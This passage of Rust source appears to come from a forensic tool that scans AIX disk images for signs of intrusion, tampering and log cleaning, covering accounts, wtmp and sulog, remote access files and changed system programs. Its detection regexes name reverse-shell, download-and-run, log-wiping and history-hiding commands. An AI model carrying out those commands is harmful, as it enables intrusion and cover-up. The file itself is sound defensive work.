//! Look for signs of intrusion, tampering and cover-up on an AIX system.
//!
//! These are leads, not proof: each has innocent explanations, and an intruder with root
//! can alter anything here. Evidence is only ever parsed, never run.

use crate::deleted::Deleted;
use crate::fs::*;
use crate::pii::{disks_of, Target};
use crate::pii_report::{disk_line, Ids};
use crate::volumes::Volume;
use anyhow::Result;
use regex::bytes::{Regex, RegexBuilder};
use sha2::{Digest, Sha256, Sha512};
use std::collections::{BTreeMap, BTreeSet, HashMap, HashSet};
use std::fs::OpenOptions;
use std::io::Write;
use std::os::unix::fs::OpenOptionsExt;
use std::path::{Path, PathBuf};

#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum Level {
    High,
    Medium,
    Info,
}

#[derive(Clone, Debug)]
pub struct Sign {
    pub level: Level,
    pub kind: &'static str,
    pub detail: String,
    pub group: String,
    pub volume: String,
    /// As it was on the AIX system.
    pub path: String,
    pub ino: u64,
    /// The time that matters for this sign, in seconds since 1970 UTC.
    pub time: Option<i64>,
    pub deleted: bool,
    pub disks: BTreeSet<PathBuf>,
}

#[derive(Default)]
pub struct Outcome {
    pub signs: Vec<Sign>,
    pub notes: Vec<String>,
}

impl Outcome {
    fn sort(&mut self) {
        self.signs
            .sort_by(|a, b| (a.level, a.kind, &a.group, &a.path).cmp(&(b.level, b.kind, &b.group, &b.path)));
    }

    /// Add what was found outside files.
    pub fn add_raw(&mut self, r: &crate::raw::Outcome) {
        self.signs.extend(r.signs.iter().cloned());
        self.notes.extend(r.notes.iter().cloned());
        self.sort();
    }
}

/// A file or directory of the system under examination.
struct Entry<'a> {
    group: &'a str,
    v: &'a Volume,
    attr: Attr,
    path: String,
    /// In a directory that another filesystem is mounted over.
    hidden: bool,
    dead: Option<&'a Deleted>,
}

/// One AIX installation, or the volumes that belong to none.
struct System<'a> {
    entries: Vec<Entry<'a>>,
    by_path: HashMap<String, usize>,
    out: Vec<Sign>,
    notes: Vec<String>,
}

const MAX_READ: u64 = 256 << 20;
/// Signs of one kind listed for one system, so that one noisy check cannot bury the rest.
const MAX_SAME: usize = 200;

fn fs_of(v: &Volume) -> Option<&dyn Fs> {
    v.fs.as_ref()?.as_ref().ok().map(|f| &**f)
}

fn content(v: &Volume, ino: u64, most: u64) -> Option<Vec<u8>> {
    let fs = fs_of(v)?;
    let m = fs.map(ino).ok()?;
    if m.size > MAX_READ {
        return None;
    }
    m.read(fs.dev(), 0, m.size.min(most) as usize).ok()
}

fn lossy(b: &[u8]) -> String {
    b.escape_ascii().to_string()
}

pub fn utc(t: i64) -> String {
    let (day, s) = (t.div_euclid(86400), t.rem_euclid(86400));
    // Days to civil date (Howard Hinnant's algorithm).
    let z = day + 719_468;
    let era = z.div_euclid(146_097);
    let doe = z.rem_euclid(146_097);
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let (d, m) = (doy - (153 * mp + 2) / 5 + 1, if mp < 10 { mp + 3 } else { mp - 9 });
    let y = yoe + era * 400 + (m <= 2) as i64;
    format!("{y:04}-{m:02}-{d:02} {:02}:{:02}:{:02}", s / 3600, s / 60 % 60, s % 60)
}

/// AIX stanza files: "name:" and then indented "attribute = value" lines. `*` is a comment.
fn stanzas(text: &[u8]) -> Vec<(String, HashMap<String, String>)> {
    let mut out: Vec<(String, HashMap<String, String>)> = vec![];
    for l in String::from_utf8_lossy(text).lines() {
        let t = l.trim();
        if t.is_empty() || t.starts_with(['*', '#']) {
            continue;
        }
        if let Some((k, v)) = t.split_once('=') {
            if let Some(s) = out.last_mut() {
                s.1.insert(k.trim().into(), v.trim().trim_matches('"').into());
            }
        } else if let Some(n) = t.strip_suffix(':') {
            out.push((n.into(), HashMap::new()));
        }
    }
    out
}

fn below(path: &str, dirs: &[&str]) -> bool {
    dirs.iter().any(|d| path.strip_prefix(d).is_some_and(|r| r.starts_with('/')))
}

const TEMPORARY: [&str; 4] = ["/tmp", "/var/tmp", "/dev", "/var/spool/uucppublic"];
const PROGRAMS: [&str; 6] =
    ["/usr/bin", "/usr/sbin", "/sbin", "/usr/lib/security", "/usr/lib/methods", "/usr/ccs"];

pub(crate) struct Command {
    pub what: &'static str,
    pub level: Level,
    pub re: Regex,
}

/// Commands worth a look in histories, scheduled jobs and start-up files.
pub(crate) fn commands() -> Vec<Command> {
    let logs = r"(wtmp|sulog|failedlogin|lastlog|_history|errlog|/audit/|syslog|cron/log|messages)";
    let list = [
        ("network shell", Level::High, r"/dev/(tcp|udp)/|\b(nc|ncat|netcat)\b.*\s-\w*[ec]\b|(perl|python[0-9.]*|ruby)\s+-e.*socket|mkfifo.*\|.*sh\b|telnet\s.*\|.*sh\b.*\|".to_string()),
        ("downloads and runs code", Level::High, r"\b(curl|wget|lwp-download)\b.*\|\s*\S*(sh|perl|python)\b".into()),
        ("clears or removes logs", Level::High, format!(r"(\brm\b|\btruncate\b|\bshred\b|\bunlink\b|/dev/null\s*>?|:\s*>|^\s*>|\becho\s*>|\bsed\s+-i|\bvi\b).*{logs}")),
        ("empties the error log", Level::High, r"\berrclear\s+0\b".into()),
        ("hides command history", Level::High, r"\bunset\s+HISTFILE|HISTFILE=(/dev/null|\s|$)|HISTSIZE=0\b|\bln\s.*/dev/null.*_history".into()),
        ("stops logging or auditing", Level::High, r"\baudit\s+(off|shutdown)\b|\bstopsrc\b.*\b(syslogd|auditd?)\b|\btrustchk\b.*\bT(E|EP)=OFF".into()),
        ("sets file times", Level::Medium, r"\btouch\s+(.*\s)?-\w*[trd]\b".into()),
        ("makes a set-UID program", Level::High, r"\bchmod\s+([4567][0-7]{3}|[ugoa]*\+\w*s)\b".into()),
        ("reads raw disk or memory", Level::Medium, r"\bif=/dev/(r?hd|r?hdisk|k?mem|r?lv)".into()),
        ("captures network traffic", Level::Medium, r"\b(tcpdump|iptrace)\b".into()),
        ("decodes hidden content", Level::Medium, r"base64\s+(-d|--decode|-D)|\buudecode\b|openssl\s+(enc|base64)\s.*-d\b".into()),
        ("changes accounts or rights", Level::Medium, r"\b(mkuser|useradd|chuser|chsec|usermod)\b|(>>|\bvi\b).*(/etc/passwd|/etc/security/(passwd|user)|/etc/sudoers|authorized_keys|\.rhosts)".into()),
        ("copies data to another host", Level::Medium, r"\b(scp|sftp|rsync)\b.*\S+@\S+|\b(tar|dd|cpio|backup)\b.*\|.*\b(ssh|rsh|nc)\b|\bcurl\b.*(\s-T\b|--upload-file|--data-binary)".into()),
        ("downloads a file", Level::Info, r"\b(curl|wget)\b.*(https?|ftp)://".into()),
        ("runs something from a temporary directory", Level::Medium, r"(^|[;&|]\s*|\bsh\s+|nohup\s+)(/var)?/tmp/\S+".into()),
        ("removes scheduled jobs", Level::Medium, r"\bcrontab\s+-r\b".into()),
    ];
    list.into_iter()
        .map(|(what, level, re)| Command {
            what,
            level,
            re: RegexBuilder::new(&re).unicode(false).multi_line(true).build().expect(what),
        })
        .collect()
}

/// A command line fit to print: escaped, short, and without passwords.
pub(crate) fn shown(line: &[u8]) -> String {
    let secret = RegexBuilder::new(
        r"(pass(word|wd|phrase)?|pwd|secret|token|api_?key)(\s*[=:]\s*|\s+)\S+|://[^/@\s]+@|\s-p\S+|authorization:.*",
    )
    .unicode(false)
    .case_insensitive(true)
    .build()
    .expect("secret");
    let l = secret.replace_all(line, &b" [masked] "[..]);
    let s = lossy(l.trim_ascii());
    s.chars().take(200).collect()
}

/// One login record: AIX utmp.h, 648 bytes, big-endian.
#[derive(Debug, PartialEq)]
struct Login {
    user: String,
    kind: u16,
    time: i64,
    host: String,
    blank: bool,
}

const LOGIN: usize = 648;

/// None if the file does not have this layout.
fn logins(b: &[u8]) -> Option<Vec<Login>> {
    let text = |b: &[u8]| lossy(b.split(|&c| c == 0).next().unwrap_or_default());
    let all: Vec<Login> = b
        .as_chunks::<LOGIN>()
        .0
        .iter()
        .map(|r| Login {
            user: text(&r[..256]),
            kind: u16::from_be_bytes([r[340], r[341]]),
            time: match i64::from_be_bytes(r[344..352].try_into().unwrap()) {
                // A 32-bit program may leave rubbish in the upper half.
                t if (0..1 << 33).contains(&t) => t,
                _ => i32::from_be_bytes(r[348..352].try_into().unwrap()) as i64,
            },
            host: text(&r[356..612]),
            blank: r.iter().all(|&c| c == 0),
        })
        .collect();
    let good = all.iter().filter(|l| l.blank || (l.kind <= 9 && l.time > 315_532_800)).count();
    (good * 10 >= all.len() * 9).then_some(all)
}

impl<'a> System<'a> {
    fn get(&self, path: &str) -> Option<&Entry<'a>> {
        self.by_path.get(path).map(|&i| &self.entries[i])
    }

    fn read(&self, path: &str) -> Option<Vec<u8>> {
        let e = self.get(path).filter(|e| e.attr.mode & S_IFMT == S_IFREG)?;
        content(e.v, e.attr.ino, u64::MAX)
    }

    fn sign(e: &Entry, level: Level, kind: &'static str, detail: String, time: Option<i64>) -> Sign {
        let map = fs_of(e.v).and_then(|f| f.map(e.attr.ino).ok());
        Sign {
            level,
            kind,
            detail,
            group: e.group.into(),
            volume: e.v.name.clone(),
            path: e.path.clone(),
            ino: e.attr.ino,
            time,
            deleted: e.dead.is_some(),
            disks: disks_of(e.v, e.attr.ino, map.as_ref()),
        }
    }

    fn at(&mut self, path: &str, level: Level, kind: &'static str, detail: String, time: Option<i64>) {
        if let Some(e) = self.get(path) {
            let s = Self::sign(e, level, kind, detail, time);
            self.out.push(s);
        }
    }

    // ---------------------------------------------------------------- accounts

    fn accounts(&mut self) {
        let Some(b) = self.read("/etc/passwd") else { return };
        let mut uids: BTreeMap<String, Vec<String>> = BTreeMap::new();
        for l in String::from_utf8_lossy(&b).lines() {
            let f: Vec<&str> = l.split(':').collect();
            if f.len() < 7 || f[0].is_empty() || f[0].starts_with(['+', '-']) {
                continue;
            }
            uids.entry(f[2].trim().into()).or_default().push(f[0].into());
            if f[1].is_empty() {
                self.at("/etc/passwd", Level::High, "account without a password", f[0].into(), None);
            }
        }
        for (uid, names) in uids {
            if uid.parse() == Ok(0) {
                for n in names.iter().filter(|n| *n != "root") {
                    self.at("/etc/passwd", Level::High, "second account with root's UID 0", n.clone(), None);
                }
            } else if names.len() > 1 {
                let d = format!("UID {uid}: {}", names.join(", "));
                self.at("/etc/passwd", Level::Medium, "accounts share a UID", d, None);
            }
        }
        const SHADOW: &str = "/etc/security/passwd";
        for (user, a) in self.read(SHADOW).map(|b| stanzas(&b)).unwrap_or_default() {
            if a.get("password").is_some_and(String::is_empty) {
                self.at(SHADOW, Level::High, "account without a password", user.clone(), None);
            }
            if let (Some(t), "root") = (a.get("lastupdate").and_then(|t| t.parse().ok()), &*user) {
                self.at(SHADOW, Level::Info, "root password last changed", String::new(), Some(t));
            }
        }
    }

    // ------------------------------------------------------------------ logins

    fn login_records(&mut self) {
        const WTMP: &str = "/var/adm/wtmp";
        const FAILED: &str = "/etc/security/failedlogin";
        let parse = |s: &mut Self, path: &str| {
            let b = s.read(path)?;
            let l = logins(&b);
            if l.is_none() {
                s.notes.push(format!("{path}: record layout not understood, NOT CHECKED"));
            }
            l
        };
        let good = parse(self, WTMP).unwrap_or_default();
        let bad = parse(self, FAILED).unwrap_or_default();

        for (path, list) in [(WTMP, &good), (FAILED, &bad)] {
            let n = list.iter().filter(|l| l.blank).count();
            if n > 0 {
                let d = format!("{n} of {} records are all zeros, as log cleaners leave them", list.len());
                self.at(path, Level::High, "login records erased", d, None);
            }
            let (mut newest, mut back) = (0, None);
            for l in list.iter().filter(|l| !l.blank) {
                if matches!(l.kind, 3 | 4) {
                    newest = 0;
                } else if l.time + 3600 < newest && back.is_none() {
                    back = Some((l.time, newest));
                }
                newest = newest.max(l.time);
            }
            if let Some((t, after)) = back {
                let d = format!("a record from {} follows one from {}", utc(t), utc(after));
                self.at(path, Level::Medium, "login records out of order", d, Some(t));
            }
        }
        for w in good.windows(2).filter(|w| w[0].kind == 3 && w[1].kind == 4) {
            let by = w[1].time - w[0].time;
            if by.abs() > 300 {
                let d = format!("by {by} seconds, from {} to {}", utc(w[0].time), utc(w[1].time));
                self.at(WTMP, Level::Medium, "system clock changed", d, Some(w[1].time));
            }
        }

        // (user, host) -> (logins, first, last)
        let mut from: BTreeMap<(&str, &str), (u64, i64, i64)> = BTreeMap::new();
        for l in good.iter().filter(|l| l.kind == 7 && !l.host.is_empty()) {
            let e = from.entry((&l.user, &l.host)).or_insert((0, l.time, l.time));
            *e = (e.0 + 1, e.1.min(l.time), e.2.max(l.time));
        }
        for ((user, host), (n, a, b)) in &from {
            let (level, kind) = match *user {
                "root" => (Level::Medium, "root logged in directly from another host"),
                _ => (Level::Info, "remote logins"),
            };
            let d = format!("{user} from {host}: {n} times, {} to {}", utc(*a), utc(*b));
            self.at(WTMP, level, kind, d, Some(*b));
        }
        let mut tries: BTreeMap<&str, Vec<i64>> = BTreeMap::new();
        for l in bad.iter().filter(|l| !l.blank && !l.host.is_empty()) {
            tries.entry(&l.host).or_default().push(l.time);
        }
        for (host, t) in tries.iter().filter(|(_, t)| t.len() >= 10) {
            let (a, b) = (*t.iter().min().unwrap_or(&0), *t.iter().max().unwrap_or(&0));
            let span = format!("{} failures from {host}, {} to {}", t.len(), utc(a), utc(b));
            // A success after most of the failures and within a day of the last.
            let hit =
                good.iter().find(|l| l.kind == 7 && l.host == **host && l.time >= a && l.time <= b + 86400);
            match hit {
                Some(l) => {
                    let d = format!("{span}; then {} logged in from there at {}", l.user, utc(l.time));
                    self.at(FAILED, Level::High, "password guessing that may have worked", d, Some(l.time));
                }
                None => self.at(FAILED, Level::Medium, "password guessing", span, Some(b)),
            }
        }
    }

    /// Lines such as "SU 12/23 09:54 + pts/0 alice-root".
    fn su(&mut self) {
        const SULOG: &str = "/var/adm/sulog";
        let Some(b) = self.read(SULOG) else { return };
        let mut n: BTreeMap<(String, bool), (u64, String)> = BTreeMap::new();
        let mut odd = 0;
        for l in String::from_utf8_lossy(&b).lines().filter(|l| !l.trim().is_empty()) {
            let f: Vec<&str> = l.split_whitespace().collect();
            let ok = f.iter().position(|w| matches!(*w, "+" | "-"));
            let (Some(i), Some((who, to))) = (ok, f.last().and_then(|w| w.rsplit_once('-'))) else {
                odd += 1;
                continue;
            };
            if to == "root" && who != "root" {
                let e = n.entry((who.into(), f[i] == "+")).or_default();
                *e = (e.0 + 1, f[1.min(i)..i].join(" "));
            }
        }
        for ((who, ok), (n, last)) in n {
            let d = format!("{who}: {n} times, last {last} (no year, local time)");
            match (ok, n) {
                (true, _) => self.at(SULOG, Level::Info, "su to root", d, None),
                (false, 5..) => self.at(SULOG, Level::Medium, "repeated failed su to root", d, None),
                _ => {}
            }
        }
        if odd > 0 {
            self.notes.push(format!("{SULOG}: {odd} lines not understood"));
        }
    }

    // -------------------------------------------------------------------- logs

    fn logs(&mut self) {
        for p in [
            "/var/adm/wtmp",
            "/etc/security/failedlogin",
            "/var/adm/sulog",
            "/var/adm/cron/log",
            "/var/adm/ras/errlog",
        ] {
            let dir = &p[..p.rfind('/').unwrap_or(0)];
            match self.get(p).map(|e| (e.attr.clone(), e.v)) {
                None if self.get(dir).is_some() => {
                    self.at(dir, Level::Medium, "log is missing", p.into(), None);
                }
                None => {}
                Some((a, v)) if a.mode & S_IFMT == S_IFLNK => {
                    let to = fs_of(v).and_then(|f| f.readlink(a.ino).ok()).unwrap_or_default();
                    self.at(p, Level::High, "log is a link", format!("to {}", lossy(&to)), Some(a.ctime.sec));
                }
                Some((a, _)) if a.size == 0 => {
                    self.at(p, Level::Medium, "log is empty", String::new(), Some(a.mtime.sec));
                }
                Some(_) => {}
            }
        }
        const CONF: &str = "/etc/syslog.conf";
        if let Some(b) = self.read(CONF) {
            if !String::from_utf8_lossy(&b)
                .lines()
                .any(|l| !l.trim().is_empty() && !l.trim().starts_with('#'))
            {
                self.at(
                    CONF,
                    Level::Info,
                    "syslog is not configured",
                    "the AIX default: nothing is logged".into(),
                    None,
                );
            }
        }
    }

    // ---------------------------------------------- histories, jobs and start-up

    fn command_files(&mut self) {
        let commands = commands();
        let mut found = vec![];
        for e in &self.entries {
            let name = e.path.rsplit('/').next().unwrap_or_default();
            let history = matches!(name, ".sh_history" | ".bash_history" | ".ksh_history" | ".history")
                || (e.dead.is_some() && name.contains("sh_history"));
            let job = below(&e.path, &["/var/spool/cron/crontabs", "/var/spool/cron/atjobs", "/etc/rc.d"])
                || e.path.starts_with("/etc/rc.")
                || matches!(&*e.path, "/etc/inittab" | "/etc/profile" | "/etc/environment")
                || matches!(name, ".profile" | ".kshrc" | ".bashrc" | ".bash_profile");
            if !(history || job) || e.attr.is_dir() {
                continue;
            }
            if e.attr.mode & S_IFMT == S_IFLNK {
                let to = fs_of(e.v).and_then(|f| f.readlink(e.attr.ino).ok()).unwrap_or_default();
                if history && to == b"/dev/null" {
                    let t = Some(e.attr.ctime.sec);
                    found.push(Self::sign(
                        e,
                        Level::High,
                        "command history goes to /dev/null",
                        String::new(),
                        t,
                    ));
                }
                continue;
            }
            if history && e.attr.size == 0 {
                let t = Some(e.attr.mtime.sec);
                found.push(Self::sign(e, Level::Medium, "command history is empty", String::new(), t));
            }
            let Some(b) = content(e.v, e.attr.ino, u64::MAX) else { continue };
            // ksh histories separate commands with NULs.
            for l in b.split(|&c| matches!(c, b'\n' | 0)) {
                let l = l.trim_ascii_start();
                if l.first() == Some(&b'#') {
                    continue;
                }
                for c in commands.iter().filter(|c| c.re.is_match(l)) {
                    let place = if history { "in history" } else { "in a scheduled job or start-up file" };
                    let d = format!("{} ({place}): {}", c.what, shown(l));
                    let t = Some(e.attr.mtime.sec);
                    found.push(Self::sign(e, c.level, "suspicious command", d, t));
                }
                let preload = l.windows(11).any(|w| w == b"LDR_PRELOAD");
                if job && preload {
                    found.push(Self::sign(e, Level::High, "library preloaded into programs", shown(l), None));
                }
            }
        }
        self.out.extend(found);
    }

    /// What root runs by itself must not be changeable by others.
    fn run_by_root(&mut self) {
        let path = Regex::new(r"/[A-Za-z0-9_./+-]+").expect("path");
        let mut run: BTreeMap<String, &'static str> = BTreeMap::new();
        for from in ["/var/spool/cron/crontabs/root", "/etc/inittab"] {
            for l in self.read(from).unwrap_or_default().split(|&c| c == b'\n') {
                if l.first().is_some_and(|c| !matches!(c, b'#' | b':' | b'*')) || from.ends_with("root") {
                    for m in path.find_iter(l).filter(|_| l.first() != Some(&b'#')) {
                        run.insert(String::from_utf8_lossy(m.as_bytes()).into_owned(), from);
                    }
                }
            }
        }
        for (p, from) in run {
            let Some(a) = self.get(&p).map(|e| e.attr.clone()) else { continue };
            if a.mode & S_IFMT != S_IFREG || a.mode & 0o111 == 0 {
                continue;
            }
            let d = format!("named in {from}; mode {:04o}, owner UID {}", a.mode & 0o7777, a.uid);
            if a.mode & 0o002 != 0 {
                self.at(&p, Level::High, "root runs a program anyone can change", d, Some(a.ctime.sec));
            } else if a.uid > 99 {
                self.at(&p, Level::Medium, "root runs a program another user owns", d, Some(a.ctime.sec));
            }
        }
    }

    // ----------------------------------------------------------- remote access

    fn remote_access(&mut self) {
        let mut found = vec![];
        for e in self.entries.iter().filter(|e| e.attr.mode & S_IFMT == S_IFREG) {
            let name = e.path.rsplit('/').next().unwrap_or_default();
            let t = Some(e.attr.mtime.sec);
            let lines = || -> Vec<String> {
                let b = content(e.v, e.attr.ino, 1 << 20).unwrap_or_default();
                let l = String::from_utf8_lossy(&b);
                l.lines()
                    .map(str::trim)
                    .filter(|l| !l.is_empty() && !l.starts_with('#'))
                    .map(Into::into)
                    .collect()
            };
            if matches!(name, "authorized_keys" | "authorized_keys2") {
                let l = lines();
                let forced = l.iter().filter(|l| l.contains("command=")).count();
                let d =
                    format!("{} keys, {forced} limited to one command; owner UID {}", l.len(), e.attr.uid);
                found.push(Self::sign(e, Level::Info, "SSH keys that can log in", d, t));
            } else if name == ".rhosts" || e.path == "/etc/hosts.equiv" {
                let l = lines();
                if l.iter().any(|l| l.split_whitespace().any(|w| w == "+")) {
                    let d = "contains \"+\"".into();
                    found.push(Self::sign(e, Level::High, "login without a password from any host", d, t));
                } else if !l.is_empty() {
                    let d = format!("{} entries", l.len());
                    found.push(Self::sign(
                        e,
                        Level::Medium,
                        "login without a password from listed hosts",
                        d,
                        t,
                    ));
                }
            } else if name == "sshd_config" {
                for l in lines() {
                    let w: Vec<String> = l.split_whitespace().take(2).map(str::to_lowercase).collect();
                    if w == ["permitemptypasswords", "yes"] {
                        found.push(Self::sign(
                            e,
                            Level::High,
                            "SSH allows empty passwords",
                            String::new(),
                            t,
                        ));
                    } else if w == ["permitrootlogin", "yes"] {
                        found.push(Self::sign(e, Level::Info, "SSH allows root to log in", String::new(), t));
                    }
                }
            } else if e.path == "/etc/inetd.conf" {
                for l in lines() {
                    let f: Vec<&str> = l.split_whitespace().collect();
                    let program = f.get(5..).unwrap_or_default();
                    if program.iter().any(|w| {
                        matches!(w.rsplit('/').next(), Some("sh" | "ksh" | "bash" | "csh" | "ksh93"))
                    }) {
                        found.push(Self::sign(
                            e,
                            Level::High,
                            "inetd gives out a shell",
                            shown(l.as_bytes()),
                            t,
                        ));
                    } else if matches!(f[0], "telnet" | "ftp" | "shell" | "login" | "exec") {
                        found.push(Self::sign(
                            e,
                            Level::Info,
                            "unencrypted remote access is on",
                            f[0].into(),
                            t,
                        ));
                    }
                }
            }
        }
        self.out.extend(found);
    }

    // ------------------------------------------------------------------- files

    fn files(&mut self) {
        // Shells by size, to recognise copies.
        let mut shells: HashMap<u64, Vec<Vec<u8>>> = HashMap::new();
        for p in [
            "/usr/bin/sh",
            "/usr/bin/ksh",
            "/usr/bin/ksh93",
            "/usr/bin/csh",
            "/usr/bin/bash",
            "/opt/freeware/bin/bash",
        ] {
            if let Some(b) = self.read(p) {
                shells.entry(b.len() as u64).or_default().push(b);
            }
        }
        let trusted: HashSet<String> = self.trusted().into_iter().map(|t| t.0).collect();
        let mut found = vec![];
        for e in &self.entries {
            let a = &e.attr;
            let changed = Some(a.ctime.sec);
            let name = e.path.rsplit('/').next().unwrap_or_default();
            // A name made to be overlooked. `path` is escaped, so control characters show as \x.
            let sly = name.len() > 2 && name.bytes().all(|c| c == b'.')
                || name.trim() != name
                || name.starts_with(".. ")
                || name.contains("\\x0")
                || name.contains("\\x1")
                || name.contains("\\x7f");
            if sly && e.dead.is_none() {
                found.push(Self::sign(
                    e,
                    Level::Medium,
                    "name made to be overlooked",
                    format!("{name:?}"),
                    changed,
                ));
            }
            if a.mode & S_IFMT != S_IFREG {
                continue;
            }
            let temporary = below(&e.path, &TEMPORARY);
            let head = || content_head(e.v, a.ino);
            let setuid = a.mode & 0o4000 != 0 && a.mode & 0o111 != 0;
            if setuid {
                let owner = if a.uid == 0 { "root".into() } else { format!("UID {}", a.uid) };
                let d = format!("runs as {owner}, mode {:04o}", a.mode & 0o7777);
                let shell = shells
                    .get(&a.size)
                    .is_some_and(|s| content(e.v, a.ino, u64::MAX).is_some_and(|b| s.contains(&b)));
                let usual = below(&e.path, &["/usr", "/opt", "/sbin"]) && !e.hidden;
                let sign = if shell {
                    Some((Level::High, "set-UID copy of a shell"))
                } else if temporary || below(&e.path, &["/home"]) || e.hidden {
                    Some((Level::High, "set-UID program in an unusual place"))
                } else if a.uid == 0 && !usual {
                    Some((Level::Medium, "set-UID program in an unusual place"))
                } else if a.uid == 0
                    && below(&e.path, &PROGRAMS)
                    && !trusted.is_empty()
                    && !trusted.contains(&e.path)
                {
                    Some((Level::Medium, "set-UID program unknown to the signature database"))
                } else {
                    None
                };
                if let Some((l, k)) = sign {
                    found.push(Self::sign(e, l, k, d, changed));
                }
            } else if temporary && a.mode & 0o111 != 0 {
                if let Some(k) = executable(&head()) {
                    found.push(Self::sign(
                        e,
                        Level::Medium,
                        "program in a temporary directory",
                        k.into(),
                        changed,
                    ));
                }
            }
            if below(&e.path, &["/dev"]) && a.mode & 0o111 == 0 && a.size > 0 {
                let d = format!("{} bytes", a.size);
                found.push(Self::sign(e, Level::Medium, "ordinary file in /dev", d, changed));
            }
            if a.mode & 0o002 != 0 && (below(&e.path, &["/etc"]) || below(&e.path, &PROGRAMS)) {
                let d = format!("mode {:04o}", a.mode & 0o7777);
                found.push(Self::sign(e, Level::Medium, "system file anyone can change", d, changed));
            }
            let packed = [".tar", ".gz", ".tgz", ".z", ".zip", ".cpio", ".bz2", ".xz", ".7z", ".bff"];
            if a.size > 50 << 20
                && (temporary || below(&e.path, &["/home"]))
                && packed.iter().any(|x| name.to_lowercase().ends_with(x))
            {
                let d = format!("{} MiB", a.size >> 20);
                found.push(Self::sign(
                    e,
                    Level::Medium,
                    "large archive, perhaps collected to take away",
                    d,
                    Some(a.mtime.sec),
                ));
            }
            if e.hidden && e.dead.is_none() {
                let d = format!("{} bytes; could not be seen while the system ran", a.size);
                found.push(Self::sign(e, Level::Medium, "file hidden under a mount point", d, changed));
            }
        }
        self.out.extend(found);
    }

    /// Path, size and hash from the Trusted Signature Database that AIX is installed with.
    fn trusted(&self) -> Vec<(String, Option<u64>, String)> {
        let db = self.read("/etc/security/tsd/tsd.dat").map(|b| stanzas(&b)).unwrap_or_default();
        db.into_iter()
            .filter(|(p, _)| p.starts_with('/'))
            .map(|(p, a)| {
                let get = |k: &str| a.get(k).cloned().unwrap_or_default();
                (p, get("size").parse().ok(), get("hash_value").to_lowercase())
            })
            .collect()
    }

    fn signatures(&mut self) {
        let db = self.trusted();
        if db.is_empty() {
            self.notes
                .push("system programs against the AIX signature database: NOT CHECKED (no tsd.dat)".into());
            return;
        }
        crate::progress::say("checking system programs against the AIX signature database");
        let (mut same, mut skipped, mut found) = (0, 0, vec![]);
        for (p, size, hash) in db {
            let Some(e) = self.get(&p).filter(|e| e.attr.mode & S_IFMT == S_IFREG) else { continue };
            let is_hash = matches!(hash.len(), 64 | 128) && hash.bytes().all(|c| c.is_ascii_hexdigit());
            let Some(b) = content(e.v, e.attr.ino, u64::MAX).filter(|_| is_hash) else {
                skipped += 1;
                continue;
            };
            let now = match hash.len() {
                64 => crate::lvm::hex(&Sha256::digest(&b)),
                _ => crate::lvm::hex(&Sha512::digest(&b)),
            };
            if now == hash {
                same += 1;
                continue;
            }
            let size = size.map_or("VOLATILE".into(), |s| s.to_string());
            let d = format!("size {} (database: {size}), hash {now}", b.len());
            let t = Some(e.attr.ctime.sec);
            found.push(Self::sign(
                e,
                Level::High,
                "system file differs from the AIX signature database",
                d,
                t,
            ));
        }
        // If nothing matches, it is this check that is wrong.
        if same == 0 && !found.is_empty() {
            self.notes.push(format!(
                "AIX signature database: none of {} files match, so the hashes are not what this tool expects. NOT CHECKED",
                found.len()
            ));
            return;
        }
        self.notes.push(format!(
            "AIX signature database: {same} files match, {} differ, {skipped} have no usable hash or are unreadable",
            found.len()
        ));
        self.out.extend(found);
    }

    /// Updates change many programs at once; a change to one or two stands out.
    fn lone_changes(&mut self) {
        let mut p: Vec<&Entry> = self
            .entries
            .iter()
            .filter(|e| e.dead.is_none() && e.attr.mode & S_IFMT == S_IFREG && below(&e.path, &PROGRAMS))
            .collect();
        p.sort_by_key(|e| e.attr.ctime.sec);
        let mut found = vec![];
        for c in p.chunk_by(|a, b| b.attr.ctime.sec - a.attr.ctime.sec <= 3600).filter(|c| c.len() <= 2) {
            for e in c {
                let d = format!("content last modified {}", utc(e.attr.mtime.sec));
                found.push(Self::sign(
                    e,
                    Level::Medium,
                    "system program changed on its own",
                    d,
                    Some(e.attr.ctime.sec),
                ));
            }
        }
        // The latest matter most, if there are too many to list.
        found.reverse();
        self.out.extend(found);
    }

    fn deletions(&mut self) {
        let mut d: Vec<&Entry> = self.entries.iter().filter(|e| e.dead.is_some()).collect();
        d.sort_by_key(|e| e.attr.ctime.sec);
        let mut found = vec![];
        for c in d.chunk_by(|a, b| b.attr.ctime.sec - a.attr.ctime.sec <= 60).filter(|c| c.len() >= 20) {
            let (a, b) = (c[0].attr.ctime.sec, c[c.len() - 1].attr.ctime.sec);
            let detail = format!("{} files, {} to {}; the first is shown", c.len(), utc(a), utc(b));
            found.push(Self::sign(c[0], Level::Info, "many files deleted at once", detail, Some(a)));
        }
        let telling =
            ["_history", "wtmp", "sulog", "failedlogin", "authorized_keys", "errlog", ".rhosts", "syslog"];
        for e in d {
            let t = Some(e.attr.ctime.sec);
            if telling.iter().any(|n| e.path.contains(n)) {
                let detail = format!("{} bytes", e.attr.size);
                found.push(Self::sign(e, Level::Medium, "log, history or access file deleted", detail, t));
            } else if let Some(k) = executable(&content_head(e.v, e.attr.ino)) {
                found.push(Self::sign(
                    e,
                    Level::Info,
                    "program deleted",
                    format!("{k}, owner UID {}", e.attr.uid),
                    t,
                ));
            }
        }
        self.out.extend(found);
    }
}

fn content_head(v: &Volume, ino: u64) -> Vec<u8> {
    content(v, ino, 64).unwrap_or_default()
}

fn executable(b: &[u8]) -> Option<&'static str> {
    match b {
        [0x01, 0xdf, ..] => Some("AIX program, 32-bit"),
        [0x01, 0xf7, ..] => Some("AIX program, 64-bit"),
        [0x7f, b'E', b'L', b'F', ..] => Some("ELF program, not native to AIX"),
        [b'#', b'!', ..] => Some("script"),
        _ => None,
    }
}

type Mounts<'a> = Vec<(String, usize, &'a Volume)>;

/// Read one system's filesystems into a tree of AIX paths.
fn load<'a>(targets: &'a [Target<'a>], mounts: &Mounts<'a>) -> System<'a> {
    let mut s = System { entries: vec![], by_path: HashMap::new(), out: vec![], notes: vec![] };
    let points: HashSet<&str> = mounts.iter().map(|m| m.0.as_str()).collect();
    let mut unreadable = 0u64;
    for (at, t, v) in mounts {
        let (t, v): (&'a Target, &'a Volume) = (&targets[*t], v);
        let Some(fs) = fs_of(v) else { continue };
        let base = at.trim_end_matches('/').to_string();
        let mut seen = HashSet::from([ROOT_INO]);
